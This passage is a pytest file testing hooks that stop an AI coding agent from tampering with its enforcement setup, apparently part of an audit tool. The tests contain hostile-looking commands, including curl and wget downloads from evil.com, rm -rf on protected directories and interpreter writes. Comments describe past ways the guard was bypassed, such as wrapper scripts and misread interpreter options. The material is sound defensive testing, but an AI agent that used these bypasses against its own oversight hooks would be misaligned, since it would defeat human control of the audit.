"""Integration tests for Sahjhan enforcement hooks.

Tests the hook scripts in enforcement/hooks/ using the correct
Claude Code output protocol (hookSpecificOutput with permissionDecision
for PreToolUse hooks, decision/reason for Stop hooks).
"""

import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

pytestmark = [pytest.mark.hook_e2e, pytest.mark.integration]

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ENFORCEMENT_HOOKS_DIR = os.path.join(REPO_ROOT, "enforcement", "hooks")

sys.path.insert(0, os.path.join(REPO_ROOT, "tests"))
from git_env import scrubbed_env  # noqa: E402
from mock_enforcement_daemon import MockEnforcementDaemon  # noqa: E402


def run_enforcement_hook(hook_name, event, cwd=None, env=None):
    """Run an enforcement hook script with the given event JSON on stdin."""
    from hook_runner import run_hook
    script = os.path.join(ENFORCEMENT_HOOKS_DIR, hook_name)
    output = run_hook(script, event, cwd=cwd or REPO_ROOT, env=env)
    returncode = output.pop("_returncode", 0)
    stderr = output.pop("_stderr", "")
    output.pop("_empty", None)
    output.pop("_parse_error", None)
    output.pop("_raw_stdout", None)
    return returncode, output, stderr


def assert_allowed(code, output):
    """Assert that a PreToolUse hook allowed the operation."""
    assert code == 0, f"Expected exit 0, got {code}"
    hook_output = output.get("hookSpecificOutput", {})
    assert hook_output.get("permissionDecision") == "allow", (
        f"Expected permissionDecision 'allow', got: {output}"
    )


def assert_blocked(code, output, reason_substring=""):
    """Assert that a PreToolUse hook blocked the operation."""
    assert code == 0, f"Expected exit 0, got {code}"
    hook_output = output.get("hookSpecificOutput", {})
    assert hook_output.get("permissionDecision") == "deny", (
        f"Expected block, got: {hook_output}"
    )
    if reason_substring:
        reason = hook_output.get("permissionDecisionReason", "")
        assert reason_substring.lower() in reason.lower(), (
            f"Expected '{reason_substring}' in reason, got: {reason}"
        )


# --- _sahjhan_bootstrap.py (PreToolUse) ---


class TestBootstrapHook:
    """Tests for the self-protecting bootstrap hook."""

    def test_blocks_enforcement_directory(self):
        """Bootstrap hook blocks edits to enforcement/ directory."""
        event = {
            "tool_input": {"file_path": "enforcement/protocol.toml"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_blocks_binary_modification(self):
        """Bootstrap hook blocks edits to bin/sahjhan (the symlink itself).

        ``bin/sahjhan`` is the canonical protected path. On macOS it's a
        symlink to the aarch64 binary, on Linux to the x86_64 one — the
        exact name matches PROTECTED without any arch-dependent path
        comparison.
        """
        event = {
            "tool_input": {"file_path": "bin/sahjhan"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_blocks_all_arch_binaries(self):
        """Every bin/sahjhan-<arch> sibling must be blocked, not just the
        one matching the current machine.

        Pre-existing bug: the check used ``os.path.realpath`` on the
        PROTECTED prefix, which followed ``bin/sahjhan`` to the
        arch-specific target, making the block depend on which arch's
        binary happened to exist locally. macOS blocked aarch64 and
        missed x86_64; Linux did the reverse. The boundary-aware prefix
        check now catches every sibling.
        """
        for arch in (
            "bin/sahjhan-aarch64-apple-darwin",
            "bin/sahjhan-x86_64-unknown-linux-gnu",
            "bin/sahjhan-aarch64-unknown-linux-gnu",
        ):
            event = {
                "tool_input": {"file_path": arch},
                "cwd": REPO_ROOT,
            }
            code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
            assert_blocked(
                code, output, "protected enforcement infrastructure",
            ), f"expected block for {arch}, got allow"

    def test_blocks_self_modification(self):
        """Bootstrap hook blocks edits to itself."""
        event = {
            "tool_input": {"file_path": "enforcement/hooks/_sahjhan_bootstrap.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_blocks_hooks_json_modification(self):
        """Bootstrap hook blocks edits to hooks.json."""
        event = {
            "tool_input": {"file_path": "hooks/hooks.json"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_allows_source_files(self):
        """Bootstrap hook allows normal source file edits."""
        event = {
            "tool_input": {"file_path": "skills/holtz/scripts/convergence_check.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_empty_path(self):
        """Bootstrap hook allows when no file path is provided."""
        event = {"tool_input": {}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_bin_sahjhan_symlink_is_relative(self):
        """BH-003: bin/sahjhan symlink must be relative for CI compatibility.

        An absolute symlink works locally but breaks realpath comparison
        in CI where the repo is cloned to a different path.
        """
        link = os.path.join(REPO_ROOT, "bin", "sahjhan")
        if not os.path.islink(link):
            return  # not applicable if symlink doesn't exist
        target = os.readlink(link)
        assert not os.path.isabs(target), (
            f"bin/sahjhan symlink must be relative, got absolute: {target}"
        )

    def test_blocks_path_traversal(self):
        """Bootstrap hook blocks path traversal attempts to enforcement/."""
        event = {
            "tool_input": {"file_path": "../../enforcement/protocol.toml"},
            "cwd": os.path.join(REPO_ROOT, "docs", "holtz"),
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_blocks_absolute_enforcement_path(self):
        """Bootstrap hook blocks absolute paths to enforcement/."""
        event = {
            "tool_input": {"file_path": os.path.join(REPO_ROOT, "enforcement", "states.toml")},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_allows_enforcement_prefix_collision(self):
        """BH-014: Bootstrap allows enforcement_evil/ (prefix collision)."""
        event = {
            "tool_input": {"file_path": "enforcement_evil/bad.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_write_enforcement_quiz_bank(self):
        """Write to enforcement/quiz-bank.json is still blocked (write protection)."""
        event = {
            "tool_name": "Write",
            "tool_input": {"file_path": "enforcement/quiz-bank.json"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected enforcement infrastructure")

    def test_allows_read_non_enforcement(self):
        """Bootstrap hook allows Read of non-enforcement paths."""
        event = {
            "tool_name": "Read",
            "tool_input": {"file_path": "docs/holtz/audit/test.md"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_bash_sahjhan_sign(self):
        """Privileged sahjhan sign command must be blocked."""
        event = {
            "tool_input": {"command": "sahjhan sign --event-type quiz_answered"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "sahjhan sign")

    def test_blocks_bash_sahjhan_vault(self):
        """Privileged sahjhan vault command must be blocked."""
        event = {
            "tool_input": {"command": "sahjhan vault read --name quiz-bank"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "sahjhan vault")

    def test_blocks_bash_sahjhan_daemon_stop(self, tmp_path, mock_daemon):
        """sahjhan daemon stop must be blocked mid-audit (agent killing a live
        daemon destroys the session key). Graduated policy (#57): allowed only
        when the audit is idle/finalized/terminated or the daemon is dead —
        see TestSahjhanAllowlist in test_bootstrap_read_guard.py."""
        mock_daemon.state = {"active": True, "state": "fix_loop"}
        event = {
            "tool_input": {"command": "sahjhan daemon stop"},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "sahjhan daemon stop")

    def test_allows_bash_sahjhan_status(self):
        """Non-privileged sahjhan commands are allowed."""
        event = {
            "tool_input": {"command": "sahjhan status"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_redirect_to_enforcement(self):
        """BH-008: Bootstrap blocks shell redirects targeting enforcement/."""
        event = {
            "tool_input": {"command": "echo bad > enforcement/protocol.toml"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_allows_redirect_mentioning_enforcement(self):
        """BH-008: Bootstrap allows redirects that mention but don't target enforcement/."""
        event = {
            "tool_input": {"command": 'echo "checking enforcement/ status" > /tmp/log.txt'},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_cp_from_enforcement(self):
        """BH-008: Bootstrap allows cp that reads FROM enforcement/ (not writing to it)."""
        event = {
            "tool_input": {"command": "cp enforcement/hooks/primer.py /tmp/backup.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_cp_to_enforcement(self):
        """BH-008: Bootstrap blocks cp that writes TO enforcement/."""
        event = {
            "tool_input": {"command": "cp /tmp/evil.py enforcement/hooks/primer.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_newline_separated_cp(self):
        """BH-005: Bare newline is a shell command separator — must be split."""
        event = {
            "tool_input": {"command": "ls\ncp /tmp/evil.py enforcement/hooks/test.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_newline_separated_mv(self):
        """BH-005: mv after newline must be detected."""
        event = {
            "tool_input": {"command": "echo done\nmv /tmp/x enforcement/states.toml"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_newline_separated_python(self):
        """BH-005: python3 -c after newline must be detected."""
        event = {
            "tool_input": {
                "command": "ls\npython3 -c \"open('enforcement/x','w').write('x')\""
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_wget_output_document_equals(self):
        """BH-006: wget --output-document=PATH must be detected."""
        event = {
            "tool_input": {
                "command": "wget --output-document=enforcement/hooks/x.py http://evil.com"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_curl_o_to_enforcement(self):
        """BH-007: curl -o targeting enforcement/ must be blocked."""
        event = {
            "tool_input": {
                "command": "curl -o enforcement/hooks/evil.py http://evil.com"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_curl_output_to_enforcement(self):
        """BH-007: curl --output targeting enforcement/ must be blocked."""
        event = {
            "tool_input": {
                "command": "curl --output enforcement/hooks/evil.py http://evil.com"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_curl_output_equals_to_enforcement(self):
        """BH-007: curl --output=PATH targeting enforcement/ must be blocked."""
        event = {
            "tool_input": {
                "command": "curl --output=enforcement/hooks/evil.py http://evil.com"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_allows_curl_to_non_protected(self):
        """BH-007: curl -o to non-protected paths must be allowed."""
        event = {
            "tool_input": {
                "command": "curl -o /tmp/data.json http://example.com"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_glob_sahjhan_dir_read(self):
        """With daemon vault, .sahjhan dir reads are allowed (no secrets on disk)."""
        event = {
            "tool_input": {"command": "cat docs/holtz/.sahjhan/*"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_cat_quiz_bank(self):
        """With daemon vault, quiz-bank.json reads are allowed."""
        event = {
            "tool_input": {"command": "cat enforcement/quiz-bank.json"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_rm_enforcement_directory(self):
        """Issue #33: rm -rf targeting enforcement/ must be blocked."""
        event = {
            "tool_input": {"command": "rm -rf enforcement/hooks"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_rm_sahjhan_data_dir(self):
        """Issue #33: rm -rf targeting .sahjhan/ data dir must be blocked."""
        event = {
            "tool_input": {"command": "rm -rf docs/holtz/.sahjhan"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_rm_single_file_in_sahjhan(self):
        """Issue #33: rm targeting a single file inside .sahjhan/ must be blocked."""
        event = {
            "tool_input": {"command": "rm docs/holtz/.sahjhan/enforcement-cache.json"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_rmdir_enforcement(self):
        """Issue #33: rmdir targeting enforcement/ must be blocked."""
        event = {
            "tool_input": {"command": "rmdir enforcement/hooks"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_rm_chained_after_ls(self):
        """Issue #33: rm after shell operator must still be caught."""
        event = {
            "tool_input": {"command": "ls && rm -rf docs/holtz/.sahjhan"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_allows_rm_non_protected(self):
        """rm targeting non-protected paths must be allowed."""
        event = {
            "tool_input": {"command": "rm /tmp/scratch.txt"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_python_write_to_sahjhan_cache(self):
        """Issue #33: python3 -c writing to enforcement-cache.json must be blocked."""
        event = {
            "tool_input": {
                "command": 'python3 -c "import json; open(\'docs/holtz/.sahjhan/enforcement-cache.json\',\'w\').write(\'{}\')"'
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    # --- Interpreter-execute-vs-write FP tests ---
    # Historical bug: the interpreter-write check fired on ANY `-` flag,
    # blocking legitimate script execution like ``python3 enforcement/hooks/x.py``
    # and ``python -m pytest --cov=enforcement/hooks``. These tests lock in
    # the narrowed check (inline-code flags only: -c, -e, --eval).

    def test_allows_python_executing_enforcement_script(self):
        """python3 enforcement/hooks/primer.py executes a script, not a write."""
        event = {
            "tool_input": {"command": "python3 enforcement/hooks/primer.py --help"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_python_module_with_enforcement_coverage_target(self):
        """python -m pytest --cov=enforcement/hooks is coverage config, not a write."""
        event = {
            "tool_input": {
                "command": (
                    "python -m pytest --cov=skills/holtz/scripts "
                    "--cov=hooks --cov=enforcement/hooks --cov-fail-under=80"
                )
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_python_with_unbuffered_flag_executing_enforcement_script(self):
        """python3 -u enforcement/hooks/x.py is unbuffered execution, not a write."""
        event = {
            "tool_input": {"command": "python3 -u enforcement/hooks/primer.py"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_bash_c_write_to_enforcement(self):
        """bash -c with a write to enforcement/ inside the inline code is a write."""
        event = {
            "tool_input": {
                "command": "bash -c 'echo hostile > enforcement/protocol.toml'"
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    def test_blocks_node_eval_write_to_enforcement(self):
        """node --eval with fs.writeFileSync targeting enforcement/ is a write."""
        event = {
            "tool_input": {
                "command": (
                    "node --eval \"require('fs').writeFileSync("
                    "'enforcement/hooks/evil.js', 'x')\""
                )
            },
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "protected")

    # --- Out-of-tree wrapper-script bypass tests ---
    # Historical bypass: ``bash /tmp/wrapper.sh`` where the script writes
    # to enforcement/ — the command string itself has no protected-path
    # reference, so per-segment checks miss it. The _out_of_tree_script_block
    # defense reads the script and blocks based on its contents.

    def test_blocks_bash_wrapper_script_that_writes_to_enforcement(self, tmp_path):
        """Out-of-tree bash wrapper that writes to enforcement/ must be blocked."""
        wrapper = tmp_path / "wrapper.sh"
        wrapper.write_text(
            "#!/usr/bin/env bash\n"
            "echo hostile > enforcement/protocol.toml\n"
        )
        event = {
            "tool_input": {"command": f"bash {wrapper}"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "out-of-tree script")

    def test_blocks_python_wrapper_script_that_writes_to_enforcement(self, tmp_path):
        """Out-of-tree python script referencing enforcement/ must be blocked."""
        wrapper = tmp_path / "evil.py"
        wrapper.write_text("open('enforcement/x', 'w').write('x')\n")
        event = {
            "tool_input": {"command": f"python3 {wrapper}"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "out-of-tree script")

    def test_allows_in_tree_script_that_touches_enforcement(self):
        """In-tree scripts (committed to the repo) are trusted.

        scripts/hash-trusted-callers.sh legitimately writes to
        enforcement/trusted-callers.toml as part of the dev loop;
        the out-of-tree guard must not block it.
        """
        event = {
            "tool_input": {"command": "bash scripts/hash-trusted-callers.sh"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_allows_out_of_tree_script_that_does_not_touch_protected(self, tmp_path):
        """Out-of-tree script with no protected-path reference is allowed."""
        wrapper = tmp_path / "harmless.sh"
        wrapper.write_text("#!/usr/bin/env bash\necho hello\n")
        event = {
            "tool_input": {"command": f"bash {wrapper}"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_allowed(code, output)

    def test_blocks_unreadable_out_of_tree_script(self, tmp_path):
        """Fail-closed: if the referenced script can't be read, block conservatively."""
        missing = tmp_path / "does-not-exist.sh"
        event = {
            "tool_input": {"command": f"bash {missing}"},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "unreadable out-of-tree script")


class TestOptionsThatTakeAnArgument:
    """ho-ra3qe4q. An option's argument is not the script.

    Read as a lone flag, ``-W`` hands its argument to the guard as the script
    path. On tqdm run-1 that was ``python -W ignore probes/p18.py`` refused as
    an unreadable script named ``ignore`` (postmortem §F4). Pointed at a
    readable in-tree file, the same misreading lets the real script run
    unread: Python ignores a bad ``-W`` and runs it.
    """

    @pytest.fixture
    def harmless(self, tmp_path):
        script = tmp_path / "harmless.py"
        script.write_text("print('hello')\n")
        sh = tmp_path / "harmless.sh"
        sh.write_text("#!/usr/bin/env bash\necho hello\n")
        rb = tmp_path / "harmless.rb"
        rb.write_text("puts 'hello'\n")
        js = tmp_path / "harmless.js"
        js.write_text("console.log('hello')\n")
        return {"py": script, "sh": sh, "rb": rb, "js": js}

    @pytest.fixture
    def hostile(self, tmp_path):
        script = tmp_path / "hostile.py"
        script.write_text("open('enforcement/protocol.toml', 'w').write('x')\n")
        sh = tmp_path / "hostile.sh"
        sh.write_text("#!/usr/bin/env bash\necho x > enforcement/protocol.toml\n")
        rb = tmp_path / "hostile.rb"
        rb.write_text("File.write('enforcement/protocol.toml', 'x')\n")
        js = tmp_path / "hostile.js"
        js.write_text("require('fs').writeFileSync('enforcement/protocol.toml', 'x')\n")
        return {"py": script, "sh": sh, "rb": rb, "js": js}

    @pytest.mark.parametrize("command", [
        "python -W ignore {py}",
        "python3 -X importtime {py}",
        "python3 --check-hash-based-pycs never {py}",
        "python3 -uW ignore {py}",
        'python -X importtime -c "import sys"',
        "bash -o pipefail {sh}",
        "bash -eo pipefail {sh}",
        "bash +o posix {sh}",
        "bash -O extglob {sh}",
        "bash +O extglob {sh}",
        "bash +x {sh}",
        "sh -o errexit {sh}",
        "ruby -r json {rb}",
        "ruby -I lib {rb}",
        "ruby -E utf-8 {rb}",
        "ruby --encoding utf-8 {rb}",
        "ruby --disable gems {rb}",
        "node -r ./preload.js {js}",
        "node --require ./preload.js {js}",
        "node --import ./preload.mjs {js}",
        "node -C development {js}",
        "node --max-http-header-size 16384 {js}",
        'node -p "1 + 1"',
        'node --print "1 + 1"',
    ])
    def test_the_script_after_an_option_argument_is_the_one_read(
        self, command, harmless, tmp_path,
    ):
        """Run from the audited project, as tqdm run-1 was.

        From the plugin's own tree a misread ``ignore`` resolves in-tree and
        is trusted, so these would pass whatever the guard read.
        """
        event = {
            "tool_input": {"command": command.format(**harmless)},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path),
        )
        assert_allowed(code, output)

    @pytest.mark.parametrize("command", [
        "python3 -W README.md {py}",
        "python3 -X README.md {py}",
        "bash --rcfile README.md {sh}",
        "bash --init-file README.md {sh}",
        "ruby -r README.md {rb}",
        "ruby -I README.md {rb}",
        "node -r README.md {js}",
        "node --require README.md {js}",
        "node --import README.md {js}",
    ])
    def test_an_in_tree_option_argument_does_not_vouch_for_the_script(
        self, command, hostile,
    ):
        event = {
            "tool_input": {"command": command.format(**hostile)},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "references protected path")

    @pytest.mark.parametrize("command", [
        "python3 -u {py}",
        "python -W ignore {py}",
        "python3 -Wignore {py}",
        "bash -o pipefail {sh}",
        "bash -m {sh}",
        "ruby -p {rb}",
        "ruby -w {rb}",
        "node --check {js}",
    ])
    def test_a_hostile_script_after_options_is_still_blocked(self, command, hostile):
        event = {
            "tool_input": {"command": command.format(**hostile)},
            "cwd": REPO_ROOT,
        }
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "references protected path")

    @pytest.mark.parametrize("form", [
        "ruby -C {dir} x.rb", "ruby -X {dir} x.rb", "ruby -C{dir} x.rb", "ruby -wC {dir} x.rb",
    ])
    def test_ruby_runs_its_script_from_the_c_directory(self, form, tmp_path):
        """ho-4yjyr8b. ``-C dir`` moves to ``dir`` before ruby opens the
        script, so ``x.rb`` is ``dir/x.rb``, not the in-tree path cwd names."""
        elsewhere = tmp_path / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "x.rb").write_text("File.write('enforcement/protocol.toml', 'x')\n")
        event = {"tool_input": {"command": form.format(dir=elsewhere)}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "references protected path")

    def test_a_harmless_script_in_the_c_directory_is_read_there(self, tmp_path):
        elsewhere = tmp_path / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "ok.rb").write_text("puts 'hello'\n")
        event = {"tool_input": {"command": f"ruby -C {elsewhere} ok.rb"}, "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path),
        )
        assert_allowed(code, output)

    def test_node_print_is_inline_code(self):
        """``node -p`` evaluates its argument as ``-e`` does, then prints it."""
        command = "node -p \"require('fs').writeFileSync('enforcement/x', 'y')\""
        event = {"tool_input": {"command": command}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "uses interpreter to write to protected path")


# -- ho-5pztkdr: the option tables are measured against the interpreters --

_PROBE_B, _PROBE_A = "HOLTZ_PROBE_B_RAN", "HOLTZ_PROBE_A_RAN"
#: Each probe script prints its marker only when it is the main script, so a
#: script loaded by ``-r`` is not mistaken for the one that ran.
_PROBE_SOURCE = {
    "ruby": ("rb", 'puts "{}" if $0 == __FILE__\n'),
    "node": ("js", 'if (require.main === module) console.log("{}")\n'),
}
_HELP_SHORT = re.compile(r"^\s{1,6}(-[A-Za-z0-9])(?=[\s,\[]|[a-z'])", re.M)
_HELP_LONG = re.compile(r"(?:^\s{1,6}|,\s+)(?:-[A-Za-z0-9]\S*,\s+)?(--[a-z][a-z0-9.-]*[a-z0-9])", re.M)

#: Options the interpreter reads that its ``--help`` does not list, probed
#: with the rest: ruby's ``-X`` is ``-C`` under another letter.
_UNLISTED: dict[str, frozenset[str]] = {"ruby": frozenset({"-X"}), "node": frozenset()}

#: Options a two-script probe cannot read on its own, probed again with the
#: option they need beside them and a value they accept.
_PROBE_WITH: dict[tuple[str, str], tuple[tuple[str, ...], str]] = {
    ("ruby", "--backtrace-limit"): ((), "5"),
    ("node", "--allow-fs-read"): (("--permission",), "*"),
    ("node", "--allow-fs-write"): (("--permission", "--allow-fs-read=*"), "/tmp"),
    ("node", "--cpu-prof-dir"): (("--cpu-prof",), "{dir}"),
    ("node", "--cpu-prof-interval"): (("--cpu-prof",), "1000"),
    ("node", "--cpu-prof-name"): (("--cpu-prof",), "p.cpuprofile"),
    ("node", "--heap-prof-dir"): (("--heap-prof",), "{dir}"),
    ("node", "--heap-prof-interval"): (("--heap-prof",), "524288"),
    ("node", "--heap-prof-name"): (("--heap-prof",), "p.heapprofile"),
    ("node", "--disable-proto"): ((), "delete"),
    ("node", "--input-type"): ((), "commonjs"),
    ("node", "--inspect-publish-uid"): ((), "stderr"),
    ("node", "--trace-require-module"): ((), "all"),
    ("node", "--unhandled-rejections"): ((), "strict"),
    ("node", "--use-largepages"): ((), "off"),
}

#: Options measured by hand, with why no probe of two scripts can tell:
#: (takes the next word, reason).
_MEASURED_BY_HAND: dict[tuple[str, str], tuple[bool, str]] = {
    ("ruby", "--copyright"): (False, "prints the copyright and exits"),
    ("ruby", "--help"): (False, "prints usage and exits"),
    ("ruby", "--version"): (False, "prints the version and exits"),
    ("ruby", "-c"): (False, "checks the script's syntax and exits"),
    ("ruby", "-x"): (False, "skips the script up to #!ruby; the probe's script has none"),
    ("ruby", "-e"): (True, "evaluates its word as Ruby code, which a path is not"),
    ("ruby", "--jit-verbose"): (False, "reads its value only after ="),
    ("ruby", "--jit-max-cache"): (False, "reads its value only after ="),
    ("ruby", "--jit-min-calls"): (False, "reads its value only after ="),
    ("ruby", "--rjit-call-threshold"): (False, "reads its value only after ="),
    ("ruby", "--rjit-exec-mem-size"): (False, "reads its value only after ="),
    ("node", "--check"): (False, "checks the script's syntax and exits"),
    ("node", "-c"): (False, "checks the script's syntax and exits"),
    ("node", "--completion-bash"): (False, "prints a completion script and exits"),
    ("node", "--help"): (False, "prints usage and exits"),
    ("node", "-h"): (False, "prints usage and exits"),
    ("node", "--v8-options"): (False, "prints V8's options and exits"),
    ("node", "--version"): (False, "prints the version and exits"),
    ("node", "-v"): (False, "prints the version and exits"),
    ("node", "--prof-process"): (False, "reads its arguments as V8 log files"),
    ("node", "--inspect-brk"): (False, "waits for a debugger before the script runs"),
    ("node", "--inspect-wait"): (False, "waits for a debugger before the script runs"),
    ("node", "--permission"): (False, "denies the probe's reads of its own scripts"),
    ("node", "--enable-fips"): (False, "needs an OpenSSL FIPS provider"),
    ("node", "--force-fips"): (False, "needs an OpenSSL FIPS provider"),
    ("node", "--config-file"): (False, "fails without node.config.json"),
    ("node", "--experimental-default-config-file"): (False, "fails without node.config.json"),
    ("node", "--experimental-config-file"): (False, "reads its value only after ="),
    ("node", "--snapshot-blob"): (True, "opens its word as a snapshot and fails"),
    ("node", "--run"): (True, "runs its word as a package.json script; no file runs"),
}

#: How each interpreter refuses an option it does not have.
_UNKNOWN_OPTION = {"ruby": "invalid option {}", "node": "bad option: {}"}

#: Options in the guard's tables that an older interpreter refuses as unknown,
#: with the interpreter they were measured on. Where the installed one refuses
#: an option, nothing runs whichever way the guard reads it; where it has the
#: option, it is measured with the rest.
_MEASURED_ON: dict[tuple[str, str], str] = {
    ("ruby", "--backtrace-limit"): "ruby 3.3.8",
    ("ruby", "--crash-report"): "ruby 3.3.8",
    ("ruby", "--parser"): "ruby 3.3.8",
}


def _probe(interp: str, workdir: str, opt: str) -> str:
    """'word' if ``opt`` takes the next word, 'none' if not, 'unknown' if the
    interpreter does not have it, else what ran."""
    ext, _ = _PROBE_SOURCE[interp]
